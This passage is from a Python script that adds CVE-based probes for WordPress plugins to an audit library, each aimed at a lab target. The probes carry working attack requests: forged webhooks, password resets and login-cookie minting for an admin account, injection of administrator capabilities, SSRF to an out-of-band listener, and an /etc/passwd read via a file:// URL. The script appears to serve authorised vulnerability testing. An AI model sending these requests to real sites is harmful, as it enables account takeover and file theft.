        "cve-2025-14078-paygent-webhook",
        "[PAYGENT] Forged payment webhook marks orders paid",
        "webhook", "webhook-incoming-auth", "unauthenticated", "POST",
        "{lab}/wp-json/paygent/v1/check/",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N",
        "CVE-2025-14078 (PAYGENT for WooCommerce <= 2.4.6): Missing "
        "Authorization on paygent_check_webhook combined with a "
        "permission_callback that always returns true — an "
        "unauthenticated attacker can manipulate payment callbacks "
        "and modify order statuses by sending forged payment "
        "notifications to /wp-json/paygent/v1/check/. Guard probe: a "
        "401/403 means the route refuses the call; a 200 means it "
        "answers and the auditor must confirm an order status "
        "actually changed.",
        "CVE-2025-14078", cwe="CWE-862",
        data="{}",
        headers=JSON_HEADERS,
        expected_status=401),
    _probe(
        "cve-2025-6187-bsecure-webhook",
        "[bSecure] Webhook route issues a login cookie for any email",
        "webhook", "webhook-incoming-auth", "unauthenticated", "POST",
        "{lab}/wp-json/webhook/v2/order_info/",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2025-6187 (bSecure 1.3.7-1.7.9): Privilege Escalation — "
        "the /webhook/v2/order_info/ route is registered with a "
        "permission_callback that always returns true, so an "
        "unauthenticated attacker who knows any user's email can "
        "obtain a valid login cookie and fully impersonate that "
        "account. The route is stated in the CVE without its "
        "/wp-json prefix; the prefix is the standard WordPress REST "
        "location. The marker is the wordpress_logged_in session "
        "cookie in the response headers (marker_scope headers). "
        "Replace the email with a real user email on the target.",
        "CVE-2025-6187", cwe="CWE-862",
        data='{"email": "admin@example.com"}',
        headers=JSON_HEADERS,
        vulnerable_marker="wordpress_logged_in",
        marker_scope="headers"),
    _probe(
        "cve-2024-13411-zapier-ssrf",
        "[Zapier] Subscriber profile update triggers SSRF via webhook",
        "webhook", "webhook-outgoing-ssrf", "subscriber", "POST",
        "{lab}/wp-admin/profile.php",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        "CVE-2024-13411 (Zapier for WordPress <= 1.5.1): SSRF via the "
        "updated_user() function — a subscriber can make the site "
        "send web requests to arbitrary locations when their profile "
        "is updated and the Zapier webhook fires. Setup: configure "
        "the Zapier webhook URL to the lab out-of-band listener "
        "({collaborator_url}) first, then run this probe (a profile "
        "update as subscriber). Proof is the canary hit at the "
        "listener, not the response body — this probe never claims "
        "CONFIRMED from curl alone.",
        "CVE-2024-13411", cwe="CWE-918",
        data="action=update&user_id={user_id}&first_name=wp-audit",
        expected_status=302),
    _probe(
        "cve-2024-4789-cost-calculator-webhook",
        "[Cost Calculator] Subscriber sends a demo webhook to any URL",
        "webhook", "webhook-outgoing-ssrf", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        "CVE-2024-4789 (Cost Calculator Builder Pro <= 3.1.72): SSRF "
        "via the send_demo_webhook() function — a subscriber can make "
        "web requests to arbitrary locations. The AJAX action name is "
        "derived from the CVE-named function (send_demo_webhook); "
        "verify it against the plugin source. The URL parameter name "
        "is the natural 'url' for a webhook sender; verify it too. "
        "Proof is the canary hit at the out-of-band listener, not the "
        "response body — this probe never claims CONFIRMED from curl "
        "alone.",
        "CVE-2024-4789", cwe="CWE-918",
        data="action=send_demo_webhook&url={collaborator_url}"
             "%2FWP-AUDIT-CANARY-SSRF",
        expected_status=403),
    _probe(
        "cve-2025-9539-automatorwp-import-url",
        "[AutomatorWP] Subscriber imports an automation from any URL",
        "webhook", "webhook-incoming-auth", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2025-9539 (AutomatorWP <= 5.3.6): missing capability "
        "check on automatorwp_ajax_import_automation_from_url lets a "
        "subscriber create arbitrary automations, which can lead to "
        "remote code execution or privilege escalation once an "
        "administrator activates one. The URL parameter name is the "
        "natural 'url' for an import-from-URL action; verify it "
        "against the plugin source. Guard probe: a 403 means the "
        "action refuses the low role; a 200 means it ran and the "
        "auditor must confirm an automation was created.",
        "CVE-2025-9539", cwe="CWE-94",
        data="action=automatorwp_import_automation_from_url"
             "&url={collaborator_url}%2Fautomation.json",
        expected_status=403),
    _probe(
        "cve-2025-14901-bitform-workflow",
        "[Bit Form] Unauthenticated replay of form workflows (webhooks)",
        "webhook", "webhook-incoming-auth", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N",
        "CVE-2025-14901 (Bit Form <= 2.21.6): missing authorization "
        "in triggerWorkFlow() — the nonce check only blocks requests "
        "when both the nonce verification fails and the user is "
        "logged in — so an unauthenticated attacker can replay form "
        "workflow executions and trigger all configured integrations "
        "including webhooks, email and CRM via the "
        "bitforms_trigger_workflow AJAX action, given an entry ID and "
        "log IDs from a legitimate form submission response. Fill "
        "{entry_id} and {log_id} from a real submission first. Guard "
        "probe: a 403 means the action refuses the call.",
        "CVE-2025-14901", cwe="CWE-862",
        data="action=bitforms_trigger_workflow&entry_id={entry_id}"
             "&log_id={log_id}",
        expected_status=403),
    _probe(
        "cve-2017-6514-oembed-author",
        "[WordPress core] oEmbed author disclosure via the embed route",
        "webhook", "wh-ssrf-oembed", "unauthenticated", "GET",
        "{lab}/wp-json/oembed/1.0/embed?url={lab}%2F%3Fp%3D{post_id}",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "CVE-2017-6514 (WordPress 4.7.2): the oEmbed endpoint "
        "mishandles listings of post authors — sensitive information "
        "(path disclosure) via /wp-json/oembed/1.0/embed?url=, "
        "related to the \"author_name\" substring. The author_name "
        "field itself is a normal oEmbed field, so this probe does "
        "not use it as a marker: a 200 means the endpoint answers "
        "and the auditor must inspect the response for a filesystem "
        "path in author_name.",
        "CVE-2017-6514", cwe="CWE-200"),
    _probe(
        "cve-2024-13681-uncode-oembed",
        "[Uncode] Unauthenticated file read via the oEmbed handler",
        "webhook", "wh-ssrf-oembed", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "CVE-2024-13681 (Uncode <= 2.9.1.6): arbitrary file read due "
        "to insufficient input validation in uncode_admin_get_oembed() "
        "— an unauthenticated attacker can read arbitrary files. The "
        "AJAX action name is derived from the CVE-named function "
        "(uncode_admin_get_oembed); the URL parameter name is the "
        "natural 'url' for an oEmbed fetcher — verify both against "
        "the theme source. The probe asks for /etc/passwd through "
        "the oEmbed URL; a root: line in the body = proof.",
        "CVE-2024-13681", cwe="CWE-20",
        data="action=uncode_admin_get_oembed&url=file%3A%2F%2F%2Fetc"
             "%2Fpasswd",
        expected_status=403,
        vulnerable_marker="root:"),
    # ------------------------------------------------------------------
    # Email / session
    # ------------------------------------------------------------------
    _probe(
        "cve-2026-107644-bizuno-reset-token",
        "[Bizuno] Password-reset token disclosed in the HTTP response",
        "auth-bypass", "auth-reset-token", "unauthenticated", "POST",
        "{lab}/portal/api/lostPW",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-107644 (Bizuno <= 7.4.5): Authentication Bypass via "
        "Password Reset Token Disclosure — the bizUser parameter of "
        "validateReset() on the portal/api/lostPW endpoint returns "
        "the fully-qualified reset URL (victim's live reset UUID and "
        "numeric user ID) embedded directly in the HTML response "
        "instead of by email, and the token can then be submitted to "
        "portal/api/lostVal to rewrite the victim's password. "
        "Replace bizUser with the target account's username/email. "
        "The marker is the lostVal endpoint name in the returned "
        "reset URL.",
        "CVE-2026-107644", cwe="CWE-287",
        data="bizUser=admin",
        vulnerable_marker="lostVal"),
    _probe(
        "cve-2026-110009-unzer-wc-api",
        "[Unzer] Guest-checkout endpoint logs in as any user by email",
        "auth-bypass", "auth-reset-token", "unauthenticated", "POST",
        "{lab}/?wc-api=google_pay_express",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-110009 (Unzer Payments <= 2.2.1): Authentication "
        "Bypass leading to Account Takeover — the Google Pay Express "
        "Checkout endpoint (/?wc-api=google_pay_express) accepts an "
        "attacker-controlled paymentData.email, resolves it to any "
        "existing WordPress user and calls wp_set_auth_cookie() for "
        "that user with no ownership proof. The marker is the "
        "wordpress_logged_in session cookie in the response headers "
        "(marker_scope headers). Replace the email with a real user "
        "email on the target.",
        "CVE-2026-110009", cwe="CWE-287",
        data='{"paymentData": {"email": "admin@example.com"}}',
        headers=JSON_HEADERS,
        vulnerable_marker="wordpress_logged_in",
        marker_scope="headers"),
    _probe(
        "cve-2026-104014-ceovw-reset",
        "[Email OTP Verification] Password reset without any token",
        "auth-bypass", "auth-reset-token", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-104014 (Naimur Email OTP Verification for "
        "WooCommerce <= 2.1.0): authentication bypass — the password-"
        "reset finalization endpoint "
        "(wp_ajax_nopriv_ceovw_update_new_password) authorizes the "
        "reset solely by a database row marking an email as "
        "'VERIFIED', with no timestamp check, no session binding and "
        "no per-reset token, and the row is left behind when the flow "
        "is abandoned. An unauthenticated attacker who knows the "
        "victim's email can overwrite the password and is returned a "
        "live session cookie. The email parameter is named in the "
        "CVE; the new-password parameter name is not — verify it "
        "against the plugin source. The marker is the "
        "wordpress_logged_in session cookie in the response headers.",
        "CVE-2026-104014", cwe="CWE-287",
        data="action=ceovw_update_new_password&email=admin@example.com"
             "&new_password=WP-AUDIT-NEW-PASS-1",
        vulnerable_marker="wordpress_logged_in",
        marker_scope="headers"),
    _probe(
        "cve-2026-109516-woo-telegram",
        "[Bot for Telegram] Forged bot update mints a login token",
        "auth-bypass", "email-session", "unauthenticated", "POST",
        "{lab}/wp-json/woo-telegram/v1/main/",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-109516 (Bot for Telegram on WooCommerce <= 1.3.0): "
        "Authentication Bypass — the /wp-json/woo-telegram/v1/main/ "
        "endpoint has permission_callback __return_true and no "
        "Telegram webhook signature verification, so a forged bot "
        "update with message.chat.id set to any WordPress login name "
        "resolves to that account and writes a login token "
        "(md5 of User-Agent + time). This probe tests step 1 (token "
        "issuance): a 200 means the endpoint answers the forged "
        "update. Step 2 is manual: redeem the token at "
        "?action=bftow_create_order&bftow_token=<token>, which calls "
        "wp_set_auth_cookie(). Replace the chat id with a real login "
        "name on the target.",
        "CVE-2026-109516", cwe="CWE-287",
        data='{"message": {"chat": {"id": "admin"}}}',
        headers=JSON_HEADERS),
    _probe(
        "cve-2026-15964-tng-ssoprocess",
        "[SSO for TNG] Unauthenticated password reset via SSO action",
        "auth-bypass", "auth-reset-token", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-15964 (Single Sign On For TNG <= 2.0.0): "
        "Authentication Bypass via unauthenticated password reset — "
        "ssoprocess_ajax() (wp_ajax_nopriv_ssoprocess_ajax) accepts "
        "an attacker-supplied email parameter with the "
        "setnewpassword operation and calls reset_password() on the "
        "resolved account with no ownership token. The only guard is "
        "a nonce that is publicly broadcast on every front-end page "
        "via wp_localize_script into the SSOPWDREQUIREMENT object, "
        "so any visitor can scrape a valid nonce ({nonce} "
        "placeholder). The marker is the wordpress_logged_in session "
        "cookie in the response headers. Replace the email with a "
        "real user email on the target.",
        "CVE-2026-15964", cwe="CWE-620",
        data="action=ssoprocess_ajax&email=admin@example.com"
             "&operation=setnewpassword&ssoajaxnonce={nonce}",
        vulnerable_marker="wordpress_logged_in",
        marker_scope="headers"),
    _probe(
        "cve-2026-12415-pravel-invoice-email",
        "[Invoice Generator] Unauthenticated email change, then reset",
        "auth-bypass", "auth-reset-token", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-12415 (Invoice Generator <= 1.0.0): privilege "
        "escalation — the pravel_invoice_edit_account() AJAX action "
        "(wp_ajax_nopriv_pravel_invoice_edit_account) accepts an "
        "attacker-controlled user_id and user_email and calls "
        "wp_update_user() with no authentication, ownership or nonce "
        "check, so an unauthenticated attacker can change any user's "
        "email (including an administrator's) and then trigger "
        "WordPress's password reset flow to take the account. Guard "
        "probe: a 403 means the action refuses the call; a 200 means "
        "it ran and the auditor must confirm the email actually "
        "changed.",
        "CVE-2026-12415", cwe="CWE-269",
        data="action=pravel_invoice_edit_account&user_id={user_id}"
             "&user_email=attacker@example.com",
        expected_status=403),
    _probe(
        "cve-2026-12417-pravel-change-password",
        "[SignUp & SignIn] Unauthenticated password change, empty code",
        "auth-bypass", "auth-reset-token", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-12417 (SignUp & SignIn <= 1.0.0): Authentication "
        "Bypass via weak password-reset validation — the "
        "pravel_change_password() AJAX handler "
        "(wp_ajax_nopriv_pravel_change_password) performs no nonce or "
        "capability check and only loosely compares the "
        "attacker-supplied reset_activation_code against the target's "
        "forgot_email user meta; when a user never initiated a reset, "
        "get_user_meta() returns an empty string that trivially "
        "satisfies an omitted or empty code. The probe sends an empty "
        "code with reset_user_id and new_password_custom (both named "
        "in the CVE). The marker is the wordpress_logged_in session "
        "cookie in the response headers.",
        "CVE-2026-12417", cwe="CWE-640",
        data="action=pravel_change_password&reset_user_id={user_id}"
             "&new_password_custom=WP-AUDIT-NEW-PASS-1"
             "&reset_activation_code=",
        vulnerable_marker="wordpress_logged_in",
        marker_scope="headers"),
    _probe(
        "cve-2026-7459-simple-history-react",
        "[Simple History] Subscriber reads password-reset emails from logs",
        "auth-bypass", "email-session", "subscriber", "POST",
        "{lab}/wp-json/simple-history/v1/events/1/react?_fields=context",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-7459 (Simple History <= 5.26.0): a subscriber can "
        "POST to /wp-json/simple-history/v1/events/<id>/react with "
        "_fields=context and read the full context of any event — "
        "including entries that record the full password-reset email "
        "body (reset URL with the reset key) for any user. The "
        "attacker triggers a reset for an administrator, brute-forces "
        "recent event IDs, and completes the reset. Requires the "
        "experimental-features option enabled (not the default). The "
        "probe uses event id 1; brute-force recent IDs manually if it "
        "does not hit. The marker is the reset-link event text in "
        "the response.",
        "CVE-2026-7459", cwe="CWE-640",
        vulnerable_marker="user_requested_password_reset_link"),
    _probe(
        "cve-2026-14281-wawp-signup",
        "[Automation Web Platform] Signup route sets admin capabilities",
        "auth-bypass", "email-session", "unauthenticated", "POST",
        "{lab}/wp-json/wawp/v1/signup/register",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-14281 (Automation Web Platform <= 4.8.6): Privilege "
        "Escalation — the publicly accessible POST "
        "/wp-json/wawp/v1/signup/<op> route has no permission "
        "enforcement, and finish_registration_logic copies the "
        "attacker-controlled wawp_custom_fields parameter directly "
        "into update_user_meta(), so wp_capabilities can be set by "
        "the caller and a new account registered with the "
        "administrator role. The <op> path segment value is not named "
        "in the CVE; 'register' is the natural value for a signup "
        "operation — verify it against the plugin source. When OTP "
        "verification is enabled, the otp_transient token is returned "
        "in plaintext and the magic-link handler marks it verified on "
        "any unauthenticated GET without checking the OTP value. "
        "Guard probe: a 401/403 means the route refuses the call; a "
        "200 means it ran and the auditor must confirm the account "
        "was created with the requested role.",
        "CVE-2026-14281", cwe="CWE-269",
        data='{"wawp_custom_fields": {"wp_capabilities": '
             '{"administrator": true}}}',
        headers=JSON_HEADERS,
        expected_status=401),
    _probe(
        "cve-2026-97637-jsonapi-auth-cookie",
        "[JSON API Auth] Cached admin session cookie served to anyone",
        "auth-bypass", "email-session", "unauthenticated", "GET",
        "{lab}/api/auth/generate_auth_cookie/?insecure=cool",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2026-97637 (JSON API Auth <= 3.1.2): Authentication "
        "Bypass via Cached Session Cookie Disclosure — the parent "
        "json-api plugin caches dispatch results in transients keyed "
        "only by URI and query string, so the generate_auth_cookie() "
        "endpoint (which embeds a live logged_in cookie in its JSON "
        "response body) serves that cached authenticated response to "
        "any later unauthenticated GET of the same URI. Requires the "
        "PI-Media/json-api parent plugin active with the Auth "
        "controller enabled, and a legitimate administrator must "
        "have POSTed to /api/auth/generate_auth_cookie/ within the "
        "preceding 24-hour cache TTL. The insecure=cool parameter "
        "bypasses the HTTPS gate. The marker is the logged_in cookie "
        "in the response body.",
        "CVE-2026-97637", cwe="CWE-287",
        vulnerable_marker="wordpress_logged_in"),
    _probe(
        "cve-2025-15671-welcart-fixation",
        "[Welcart] Session identifier not regenerated, attacker-set",
        "session-fixation", "auth-session-fixation",
        "unauthenticated", "GET", "{lab}/",
        "AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:H/A:N",
        "Manual check for session fixation. Provenance: "
        "CVE-2025-15671 (Welcart e-Commerce < 2.12.1: the plugin does "
        "not regenerate the session identifier on authentication and "
        "sets the session identifier from a user-supplied request "
        "parameter, so an unauthenticated attacker can fixate a shop "
        "member's session and take over the customer account after "
        "the victim logs in through an attacker-crafted request). The "
        "CVE does not name the request parameter, so no single curl "
        "can prove it. Test manually: (1) pick a session identifier "
        "value and send it as the candidate session parameter/cookie "
        "to the shop; (2) have the victim log in through the crafted "
        "request; (3) check whether the session identifier is "
        "unchanged after login and now authenticated as the victim. "
        "This probe only fetches the shop page; it never claims "
        "CONFIRMED from curl alone.",
        "CVE-2025-15671", cwe="CWE-287",
        evaluation="manual"),
    _probe(
        "cve-2026-110018-ablocks-registration",
        "[aBlocks] Contributor registers as Editor via the form route",
        "auth-bypass", "email-session", "contributor", "POST",
        "{lab}/wp-json/ablocks/v1/form-builder/registration",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N",
        "CVE-2026-110018 (aBlocks <= 2.17.0): Privilege Escalation "
        "via the /ablocks/v1/form-builder/registration REST endpoint "
        "(permission_callback __return_true) — the register() handler "
        "reads roleSlug directly from attacker-controlled block "
        "attributes without verifying formType is 'registration', so "
        "a contributor can escalate to Editor (or any "
        "non-administrator role) and receives a fully authenticated "
        "session at the elevated level via wp_set_auth_cookie(). "
        "Escalation is bounded below administrator roles. The marker "
        "is the wordpress_logged_in session cookie in the response "
        "headers. Contributor role: only in scope if the plugin is "
        "confirmed mVDP.",
        "CVE-2026-110018", cwe="CWE-269",
        data='{"roleSlug": "editor"}',
        headers=JSON_HEADERS,
        scope="out-of-scope-mvdp-only",
        vulnerable_marker="wordpress_logged_in",
        marker_scope="headers"),
]

# The generic postMessage template carries several CVEs; extend its
# cve_ids to the full provenance set.
for _probe_entry in NEW_PROBES:
    if _probe_entry["id"] == "dom-postmessage-origin":
        _probe_entry["cve_ids"] = [
            "CVE-2025-12064", "CVE-2025-12076", "CVE-2025-12077",
            "CVE-2025-12078", "CVE-2025-12079", "CVE-2024-10858",
        ]


def main():
    with open(LIB_PATH, "r", encoding="utf-8") as handle:
        library = json.load(handle)
    existing = {probe["id"] for probe in library.get("probes", [])}
    added = 0
    skipped = 0
    for probe in NEW_PROBES:
        if probe["id"] in existing:
            skipped += 1
            continue
        library["probes"].append(probe)
        existing.add(probe["id"])
        added += 1
    with open(LIB_PATH, "w", encoding="utf-8") as handle:
        json.dump(library, handle, indent=1, ensure_ascii=False)
        handle.write("\n")
    print("new probes added: %d (skipped already-present: %d)" % (added,
                                                                 skipped))
    print("library total now: %d" % len(library["probes"]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
